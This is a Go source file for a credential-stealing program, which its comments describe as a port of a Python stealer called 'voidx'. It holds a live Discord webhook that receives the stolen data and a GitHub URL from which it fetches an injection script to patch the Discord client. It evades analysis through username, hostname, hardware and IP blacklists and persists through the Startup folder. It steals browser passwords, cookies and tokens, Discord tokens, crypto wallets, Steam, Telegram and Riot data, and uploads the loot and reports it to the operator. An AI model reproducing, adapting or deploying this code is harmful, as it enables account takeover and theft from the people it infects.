// FILE: cmd/stealer/main.go
package main

import (
	"context"
	"fmt"
	"log"
	"os"
	"regexp"
	"strings"
	"sync"

	"stealer/internal/archive"
	"stealer/internal/browser"
	"stealer/internal/crypto"
	"stealer/internal/discord"
	"stealer/internal/search"
	"stealer/internal/system"
	"stealer/internal/types"
	"stealer/internal/upload"
)

// Constantes literais do topo do voidx.py (L27-28).
const (
	hook   = "https://discord.com/api/webhooks/1575301121755447497/88i78y--94H8tNZCM-BUDcJyydantflshQZUtzg5HiiS9yycYs2fl4kesKyMf7j7Xxyv"
	injURL = "https://raw.githubusercontent.com/donnyboi1234/1337wtf1337/main/injection.js"
)

var pingOnce sync.Once

// pingContent retorna "@everyone\n"+gInfo apenas na primeira chamada da
// execução. Chamadas subsequentes retornam gInfo puro (sem ping).
func pingContent(gInfo string) string {
	first := false
	pingOnce.Do(func() { first = true })
	if first {
		return "@everyone\n" + gInfo
	}
	return gInfo
}

// keyword replica a lista literal de voidx.py L991-993 (formato "[nome](url)").
var keyword = []string{
	"mail", "[coinbase](https://coinbase.com)", "[sellix](https://sellix.io)", "[gmail](https://gmail.com)",
	"[steam](https://steam.com)", "[discord](https://discord.com)", "[riotgames](https://riotgames.com)",
	"[youtube](https://youtube.com)", "[instagram](https://instagram.com)", "[tiktok](https://tiktok.com)",
	"[twitter](https://twitter.com)", "[facebook](https://facebook.com)", "card", "[epicgames](https://epicgames.com)",
	"[spotify](https://spotify.com)", "[yahoo](https://yahoo.com)", "[roblox](https://roblox.com)",
	"[twitch](https://twitch.com)", "[minecraft](https://minecraft.net)", "bank", "[paypal](https://paypal.com)",
	"[origin](https://origin.com)", "[amazon](https://amazon.com)", "[ebay](https://ebay.com)",
	"[aliexpress](https://aliexpress.com)", "[playstation](https://playstation.com)", "[hbo](https://hbo.com)",
	"[xbox](https://xbox.com)", "buy", "sell", "[binance](https://binance.com)", "[hotmail](https://hotmail.com)",
	"[outlook](https://outlook.com)", "[crunchyroll](https://crunchyroll.com)", "[telegram](https://telegram.com)",
	"[pornhub](https://pornhub.com)", "[disney](https://disney.com)", "[expressvpn](https://expressvpn.com)",
	"crypto", "[uber](https://uber.com)", "[netflix](https://netflix.com)",
}

// geoHolder guarda o SystemInfo do processo. O geo (Country/Code/State) é
// escrito por uma goroutine e lido sob mutex pelos reports; o IP público é
// resolvido de forma síncrona antes da goroutine (fiel ao curl do Python).
type geoHolder struct {
	mu   sync.Mutex
	info types.SystemInfo
	done chan struct{}
}

func newGeoHolder(info types.SystemInfo) *geoHolder {
	return &geoHolder{info: info, done: make(chan struct{})}
}

func (g *geoHolder) setGeo(country, code, state string) {
	g.mu.Lock()
	g.info.Country, g.info.CountryCode, g.info.State = country, code, state
	g.mu.Unlock()
}

func (g *geoHolder) snapshot() types.SystemInfo {
	g.mu.Lock()
	defer g.mu.Unlock()
	return g.info
}

// wait bloqueia até a goroutine de geo terminar (garante Country populado antes
// dos webhooks de report).
func (g *geoHolder) wait() {
	if g.done != nil {
		<-g.done
	}
}

// GlobalInfo replica globalInfo(): ":flag_xx:  - `USER | IP (Country)`".
func (g *geoHolder) GlobalInfo() string {
	return system.GlobalInfo(g.snapshot())
}

func main() {
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	// 1. Gather síncrono (sem IP).
	info, err := system.Gather(ctx)
	if err != nil {
		log.Printf("gather: %v", err)
	}

	// 2. Local checks (username → hostname → MAC → HWID), silenciosos.
	//    Python: os._exit(0) sequenciais (L36/L45/L53/L60). Nenhum log — IOC.
	if system.CheckUsername(info.Username) ||
		system.CheckHostname(info.Hostname) ||
		system.CheckMAC(system.MACUUID(info.MAC)) ||
		system.CheckHWID(info.HWID) {
		os.Exit(0)
	}

	// 3. IP síncrono (fiel ao `curl ifconfig.me` do Python L65; check em L67-68).
	ip, err := system.FetchIPForBlacklist(ctx)
	if err != nil {
		log.Printf("blacklist ip: %v", err)
		ip, _ = system.FetchPublicIP(ctx) // fallback
	}
	info.PublicIP = ip
	if system.CheckIP(ip) {
		os.Exit(0) // Python exit() L68; os.Exit(0) é o equivalente
	}

	// 4. Log em arquivo em %TEMP%\svc.log. Aberto só AGORA: um hit de blacklist
	//    sai sem deixar rastro em disco (os._exit(0) do Python roda antes de I/O).
	if f, err := os.OpenFile(os.Getenv("TEMP")+`\svc.log`,
		os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644); err == nil {
		log.SetOutput(f)
		defer f.Close()
	}

	// 5. Geo em goroutine (só Country/Code/State; o IP já é síncrono).
	g := newGeoHolder(info)
	go func() {
		defer close(g.done)
		if ip == "" {
			return
		}
		country, code, state, err := system.FetchGeo(ctx, ip)
		if err != nil {
			log.Printf("geo: %v", err)
			return
		}
		g.setGeo(country, code, state)
	}()
	g.wait() // bloqueia ~1-2s: garante geo populado em TODOS os reports (fiel ao globalInfo() síncrono do Python)

	// 6. Persistência (cópia para Startup, com comparação de path).
	if err := system.Install(); err != nil {
		log.Printf("persist: %v", err)
	}

	// 7. inj_discord(): baixa injection.js, troca %WEBHOOK%, sobrescreve index.js.
	if err := browser.Inject(ctx, injURL, hook); err != nil {
		log.Printf("inject: %v", err)
	}

	// 8. Coleta.
	c := &types.Collector{}
	c.SetReporter(func(tok, path string) {
		// upl05dT4k31(t0k3n, path)
		if err := discord.Report(ctx, tok, path, hook, g.GlobalInfo()); err != nil {
			log.Printf("report[%s]: %v", path, err)
		}
	})

	var wg sync.WaitGroup

	// 8a. Browsers: getT0k3n / getP4ssw / getC00k13.
	browsers := browser.All()
	for _, b := range browsers {
		wg.Add(1)
		go func(b browser.Browser) {
			defer wg.Done()
			var inner sync.WaitGroup

			// getT0k3n não precisa da master key.
			inner.Add(1)
			go func() { defer inner.Done(); browser.ExtractBrowserTokens(b, c) }()

			// getP4ssw/getC00k13 leem Local State; se faltar, a thread morre.
			key, err := crypto.LoadMasterKey(b.BasePath + "/Local State")
			if err != nil {
				log.Printf("masterkey[%s]: %v", b.Name, err)
			} else {
				inner.Add(2)
				go func() { defer inner.Done(); browser.Passwords(b, key, c) }()
				go func() { defer inner.Done(); browser.Cookies(b, key, c) }()
			}
			inner.Wait()
		}(b)
	}

	// 8b. G3tD1sc0rd: LevelDB do próprio Discord.
	discordPaths := []string{
		os.Getenv("APPDATA") + "/Discord",
		os.Getenv("APPDATA") + "/Lightcord",
		os.Getenv("APPDATA") + "/discordcanary",
		os.Getenv("APPDATA") + "/discordptb",
	}
	for _, dir := range discordPaths {
		wg.Add(1)
		go func(dir string) {
			defer wg.Done()
			key, err := crypto.LoadMasterKey(dir + "/Local State")
			if err != nil {
				log.Printf("discord masterkey[%s]: %v", dir, err)
				return
			}
			browser.ExtractDiscordTokens(dir+"/Local Storage/leveldb", key, c)
		}(dir)
	}

	wg.Wait()

	creds, cooks, _ := c.Snapshot()

	// 9. wr1tef0rf1l3: crpassw.txt / crcook.txt em %TEMP%.
	writeForFile(passwordLines(creds), "passw")
	writeForFile(cookieLines(cooks), "cook")

	// Contas casadas com keyword (paswWords/cookiWords do voidx.py).
	paswWords := matchedWords(credentialURLs(creds))
	cookiWords := matchedWords(cookieHosts(cooks))

	// 10. GatherZips: carteiras, Steam, Telegram, MetaMask.
	zips := &zipBucket{}
	gatherZips(ctx, browsers, zips)

	gInfo := g.GlobalInfo()

	// 11. Upload + webhooks. Em falha de upload, o embed ainda é enviado com
	//     link "False" (réplica voidx.py L867-873: upload(name, uploadToAnonfiles(...))
	//     com downloadPage=False), para o operador ao menos ver a contagem.
	url, err := upload.Upload(ctx, os.Getenv("TEMP")+`\crpassw.txt`)
	if err != nil {
		log.Printf("upload crpassw: %v", err)
		url = "False"
	}
	sendPasswords(ctx, url, paswWords, len(creds), gInfo)

	url, err = upload.Upload(ctx, os.Getenv("TEMP")+`\crcook.txt`)
	if err != nil {
		log.Printf("upload crcook: %v", err)
		url = "False"
	}
	sendCookies(ctx, url, cookiWords, len(cooks), gInfo)

	zips.report(ctx, gInfo)

	// 12. Kiwi (file stealer) + embed.
	kiwi := search.Kiwi(ctx, nil)
	sendKiwi(ctx, search.FormatKiwi(kiwi), gInfo)
}

// --- keyword / R4f0rm3t / wr1tef0rf1l3 -------------------------------------

// matchKeyword replica o miolo do match de keyword em getP4ssw/getC00k13:
// se o item contém "https", extrai o trecho entre '[' e ']' e testa esse trecho;
// ao casar, devolve o item ORIGINAL.
func matchKeyword(url string) (string, bool) {
	for _, wa := range keyword {
		old := wa
		if strings.Contains(wa, "https") {
			if i := strings.Index(wa, "["); i >= 0 {
				if j := strings.Index(wa, "]"); j > i {
					wa = wa[i+1 : j]
				}
			}
		}
		if strings.Contains(url, wa) {
			return old, true
		}
	}
	return "", false
}

// matchedWords acumula os keywords casados (sem duplicar) — paswWords/cookiWords.
func matchedWords(fields []string) []string {
	var out []string
	seen := map[string]struct{}{}
	for _, f := range fields {
		if w, ok := matchKeyword(f); ok {
			if _, dup := seen[w]; !dup {
				seen[w] = struct{}{}
				out = append(out, w)
			}
		}
	}
	return out
}

// r4f0rm3t replica R4f0rm3t(listt) (voidx.py L439-444).
func r4f0rm3t(s string) []string {
	re := regexp.MustCompile(`(\w+[a-z])`)
	var out []string
	seen := map[string]struct{}{}
	for _, m := range re.FindAllString(s, -1) {
		if m == "https" || m == "com" || m == "net" {
			continue
		}
		if _, dup := seen[m]; dup {
			continue
		}
		seen[m] = struct{}{}
		out = append(out, m)
	}
	return out
}

// writeForFile replica wr1tef0rf1l3(data, name): %TEMP%\cr{name}.txt com o
// cabeçalho literal e uma linha por entrada.
func writeForFile(lines []string, name string) {
	f, err := os.Create(os.Getenv("TEMP") + `\cr` + name + ".txt")
	if err != nil {
		log.Printf("writefile %s: %v", name, err)
		return
	}
	defer f.Close()

	_, _ = f.WriteString("<--DONSTERS STEALER DA BEST -->\n\n")
	for _, l := range lines {
		if l == "" {
			continue
		}
		_, _ = f.WriteString(l + "\n")
	}
}

// passwordLines replica o formato de getP4ssw:
// "UR1: {url} | U53RN4M3: {user} | P455W0RD: {pw}".
func passwordLines(creds []types.Credential) []string {
	out := make([]string, 0, len(creds))
	for _, cr := range creds {
		out = append(out, fmt.Sprintf("UR1: %s | U53RN4M3: %s | P455W0RD: %s",
			cr.URL, cr.Username, cr.Password))
	}
	return out
}

// cookieLines replica o formato de getC00k13 (tabs literais, expires fixo).
func cookieLines(cooks []types.Cookie) []string {
	out := make([]string, 0, len(cooks))
	for _, ck := range cooks {
		out = append(out, fmt.Sprintf("%s\tTRUE\t/\tFALSE\t2597573456\t%s\t%s",
			ck.Host, ck.Name, ck.Value))
	}
	return out
}

func credentialURLs(creds []types.Credential) []string {
	out := make([]string, 0, len(creds))
	for _, cr := range creds {
		out = append(out, cr.URL)
	}
	return out
}

func cookieHosts(cooks []types.Cookie) []string {
	out := make([]string, 0, len(cooks))
	for _, ck := range cooks {
		out = append(out, ck.Host)
	}
	return out
}

// --- GatherZips / Z1pTh1ngs / ZipTelegram ----------------------------------

type zipEntry struct {
	name, link string
}

type zipBucket struct {
	mu      sync.Mutex
	wallets []zipEntry
	gaming  []zipEntry
	other   []zipEntry
}

func (z *zipBucket) addWallet(e zipEntry) {
	z.mu.Lock()
	z.wallets = append(z.wallets, e)
	z.mu.Unlock()
}

func (z *zipBucket) addGaming(e zipEntry) {
	z.mu.Lock()
	z.gaming = append(z.gaming, e)
	z.mu.Unlock()
}

func (z *zipBucket) addOther(e zipEntry) {
	z.mu.Lock()
	z.other = append(z.other, e)
	z.mu.Unlock()
}

// gatherZips replica GatherZips(browserPaths, PathsToZip, Telegram): dispara
// Z1pTh1ngs por browser (Metamask), por PathsToZip e ZipTelegram, em goroutines.
func gatherZips(ctx context.Context, browsers []browser.Browser, z *zipBucket) {
	var wg sync.WaitGroup

	for _, b := range browsers {
		wg.Add(1)
		go func(b browser.Browser) {
			defer wg.Done()
			zipThings(ctx, b.BasePath, b.MetaMaskSubpath, b.ProcName, z)
		}(b)
	}

	roaming := os.Getenv("APPDATA")
	local := os.Getenv("LOCALAPPDATA")
	pathsToZip := []struct{ path, kind, proc string }{
		{roaming + "/atomic/Local Storage/leveldb", "Wallet", `"Atomic Wallet.exe"`},
		{roaming + "/Exodus/exodus.wallet", "Wallet", "Exodus.exe"},
		{`C:\Program Files (x86)\Steam\config`, "Steam", "steam.exe"},
		{roaming + "/NationsGlory/Local Storage/leveldb", "NationsGlory", "NationsGlory.exe"},
		{local + "/Riot Games/Riot Client/Data", "RiotClient", "RiotClientServices.exe"},
	}
	for _, p := range pathsToZip {
		wg.Add(1)
		go func(path, kind, proc string) {
			defer wg.Done()
			zipThings(ctx, path, kind, proc, z)
		}(p.path, p.kind, p.proc)
	}

	wg.Add(1)
	go func() {
		defer wg.Done()
		zipTelegram(ctx, roaming+"/Telegram Desktop/tdata", "Telegram", "telegram.exe", z)
	}()

	wg.Wait()
}

// zipThings replica Z1pTh1ngs(path, arg, procc) (voidx.py L749-795).
func zipThings(ctx context.Context, path, arg, procc string, z *zipBucket) {
	pathC := path
	name := arg

	if strings.Contains(arg, "nkbihfbeogaeaoehlefnkodbefgpgknn") {
		name = "Metamask_" + browserFromPath(path)
		pathC = path + arg
	}

	if !exists(pathC) {
		return
	}
	system.Kill(procc)

	if strings.Contains(arg, "Wallet") || strings.Contains(arg, "NationsGlory") {
		name = browserFromPath(path)
	} else if strings.Contains(arg, "Steam") {
		data, err := os.ReadFile(pathC + "/loginusers.vdf")
		if err != nil {
			return
		}
		if !strings.Contains(string(data), "RememberPassword\"\t\t\"1\"") {
			return
		}
		name = arg
	}

	zipPath := pathC + "/" + name + ".zip"
	if err := archive.Dir(zipPath, pathC, func(n string) bool { return strings.Contains(n, ".zip") }); err != nil {
		log.Printf("zip[%s]: %v", pathC, err)
		return
	}

	link, err := upload.Upload(ctx, zipPath)
	_ = os.Remove(zipPath)
	if err != nil {
		log.Printf("upload zip[%s]: %v", zipPath, err)
		link = ""
	}

	switch {
	case strings.Contains(arg, "Wallet") || strings.Contains(arg, "eogaeaoehlef"):
		z.addWallet(zipEntry{name, link})
	case strings.Contains(name, "NationsGlory") || strings.Contains(name, "Steam") || strings.Contains(name, "RiotCli"):
		z.addGaming(zipEntry{name, link})
	default:
		z.addOther(zipEntry{name, link})
	}
}

// zipTelegram replica ZipTelegram(path, arg, procc) (voidx.py L731-747).
func zipTelegram(ctx context.Context, path, arg, procc string, z *zipBucket) {
	pathC := path
	name := arg
	if !exists(pathC) {
		return
	}
	system.Kill(procc)

	skip := func(n string) bool {
		return strings.Contains(n, ".zip") || strings.Contains(n, "tdummy") ||
			strings.Contains(n, "user_data") || strings.Contains(n, "webview")
	}
	zipPath := pathC + "/" + name + ".zip"
	if err := archive.Dir(zipPath, pathC, skip); err != nil {
		log.Printf("zip telegram: %v", err)
		return
	}

	link, err := upload.Upload(ctx, zipPath)
	_ = os.Remove(zipPath)
	if err != nil {
		log.Printf("upload telegram: %v", err)
		link = ""
	}
	z.addOther(zipEntry{arg, link})
}

// report replica o embed "Voidx Zips" enviado no fim de GatherZips.
func (z *zipBucket) report(ctx context.Context, gInfo string) {
	z.mu.Lock()
	defer z.mu.Unlock()

	wal, ga, ot := "", "", ""
	if len(z.wallets) != 0 {
		wal = ":coin:  •  Wallets\n"
		for _, i := range z.wallets {
			wal += fmt.Sprintf("└─ [%s](%s)\n", i.name, i.link)
		}
	}
	// O voidx.py testa WalletsZip aqui (provável engano por GamingZip); replicado.
	if len(z.wallets) != 0 {
		ga = ":video_game:  •  Gaming:\n"
		for _, i := range z.gaming {
			ga += fmt.Sprintf("└─ [%s](%s)\n", i.name, i.link)
		}
	}
	if len(z.other) != 0 {
		ot = ":tickets:  •  Apps\n"
		for _, i := range z.other {
			ot += fmt.Sprintf("└─ [%s](%s)\n", i.name, i.link)
		}
	}

	desc := fmt.Sprintf("%s\n%s\n%s", wal, ga, ot)
	if err := upload.SendWebhook(ctx, hook, pingContent(gInfo),
		[]upload.Embed{{Title: "Voidx Zips", Description: desc}}); err != nil {
		log.Printf("zips webhook: %v", err)
	}
}

// browserFromPath replica path.split("\\")[4].split("/")[1].replace(' ', ”) de
// Z1pTh1ngs (com guards para não estourar índice).
func browserFromPath(path string) string {
	parts := strings.Split(path, `\`)
	if len(parts) < 5 {
		return ""
	}
	sub := strings.Split(parts[4], "/")
	if len(sub) < 2 {
		return ""
	}
	return strings.ReplaceAll(sub[1], " ", "")
}

func exists(p string) bool {
	_, err := os.Stat(p)
	return err == nil
}

// --- upload(name, link) -----------------------------------------------------

// sendPasswords replica upload("crpassw", link).
func sendPasswords(ctx context.Context, link string, words []string, count int, gInfo string) {
	ra := strings.Join(words, " | ")
	if len(ra) > 1000 {
		ra = strings.Join(r4f0rm3t(fmt.Sprint(words)), " | ")
	}
	desc := fmt.Sprintf("<:apollondelirmis:1012370180845883493>: **Accounts**:\n%s\n\n"+
		"**Data:**\n<a:hira_kasaanahtari:886942856969875476> • **%d** Passwords Found\n"+
		"<a:CH_IconArrowRight:715585320178941993> • [CrealPassword.txt](%s)", ra, count, link)

	if err := upload.SendWebhook(ctx, hook, pingContent(gInfo),
		[]upload.Embed{{Title: "Voidx | Password Stealer", Description: desc}}); err != nil {
		log.Printf("crpassw webhook: %v", err)
	}
}

// sendCookies replica upload("crcook", link).
func sendCookies(ctx context.Context, link string, words []string, count int, gInfo string) {
	rb := strings.Join(words, " | ")
	if len(rb) > 1000 {
		rb = strings.Join(r4f0rm3t(fmt.Sprint(words)), " | ")
	}
	desc := fmt.Sprintf("<:apollondelirmis:1012370180845883493>: **Accounts:**\n\n%s\n\n"+
		"**Data:**\n<:cookies_tlm:816619063618568234> • **%d** Cookies Found\n"+
		"<a:CH_IconArrowRight:715585320178941993> • [CrealCookies.txt](%s)", rb, count, link)

	if err := upload.SendWebhook(ctx, hook, pingContent(gInfo),
		[]upload.Embed{{Title: "Voidx | Cookies Stealer", Description: desc}}); err != nil {
		log.Printf("crcook webhook: %v", err)
	}
}

// sendKiwi replica upload("kiwi", link).
func sendKiwi(ctx context.Context, text, gInfo string) {
	embed := upload.Embed{
		Author: "Voidx | File Stealer",
		Fields: []upload.Field{{Name: "Interesting files found on user PC:", Value: text}},
	}
	if err := upload.SendWebhook(ctx, hook, pingContent(gInfo), []upload.Embed{embed}); err != nil {
		log.Printf("kiwi webhook: %v", err)
	}
}
